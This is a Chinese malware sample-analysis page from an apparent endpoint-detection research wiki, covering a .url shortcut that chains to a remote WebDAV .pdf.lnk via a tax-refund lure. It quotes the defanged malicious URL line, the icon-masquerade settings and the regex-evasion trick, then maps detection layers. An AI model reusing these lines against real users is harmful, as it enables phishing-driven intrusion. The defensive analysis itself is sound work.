---
title: "Windows 2026-04 跨协议跳板 .url 快捷方式（URL=file:\\refundonex.com\cloud\form_12059.pdf.lnk 级联远程 LNK 实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "Windows"
family: "WebDAV-URL-To-LNK-Chain"
sha256: "1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081"
first_seen: "2026-04-13"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1448603aebdb26b8\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip"
parent_page: "[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案.md"
attack_surface: ["Windows-URL-To-RemoteLNK-Chain", "Windows-WebDAV-Abuse"]
coercion_mechanisms: ["tax-refund-form-12059-pretext", "msedge-pdf-icon-masquerade"]
evasion_techniques: ["url-to-remote-webdav-lnk-cascading", "non-standard-file-double-backslash-syntax", "custom-guid-prop3-header"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Windows 2026-04 跨协议跳板 .url 快捷方式（URL=file:\\refundonex.com\cloud\form_12059.pdf.lnk 级联远程 LNK 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081` |
| **归档 SHA-256（MalwareBazaar）** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081` |
| **原始文件名 / 类型** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url` / `url`（`275` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `WebDAV-URL-To-LNK-Chain` |
| **首次捕获日期 / 情报标签** | `2026-04-13` / `refundonex-com, url` |
| **本地解包实样路径** | [1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/1448603aebdb26b8/1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1448603aebdb26b8\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url`) |
| **本地原始加密归档路径** | [1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip`) |
| **挂载父页面** | [[[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案]] |

## 2. 实样深度逆向摘要

2026-04-13 实时捕获的 275 字节 **`.url` -> 远程 WebDAV `.pdf.lnk` 级联攻击链实样**（`1448603a`）。样本故意采用非常规反斜杠语法 **`URL=file:\\refundonex[.]com\cloud\form_12059[.]pdf[.]lnk`**（对抗只匹配 `file://` 正斜杠的正则检测器）并配伪造 Edge PDF 图标（`IconIndex=13`），双击瞬间经 WebDAV 直接执行远端服务器托管的恶意 `.lnk`，使真正的 PowerShell/远控命令彻底留在云端不落盘！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`url` / `275` 字节
- 反斜杠语法变体 + 远程 LNK 级联：`URL=file:\\refundonex[.]com\cloud\form_12059[.]pdf[.]lnk` + `IconFile=...\msedge[.]exe`（`IconIndex=13`），以退款表单 `refundonex` 为诱饵。

## 4. 真实诱导与攻击链还原

以“退款申请表 `form_12059`”诱骗双击本地极简 `.url` -> 规避针对 `file://` 的静态规则 -> 经 WebDAV 直接触发远端 `form_12059.pdf.lnk` -> 内存拉取运行窃密或远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 规范化 `file:` 后任意正/反斜杠外网域名与 `.lnk`/`.vbs` 远程引用即刻判黑；`HSDR` 阻断从 WebDAV 远程路径加载执行 `.lnk` 快捷方式。
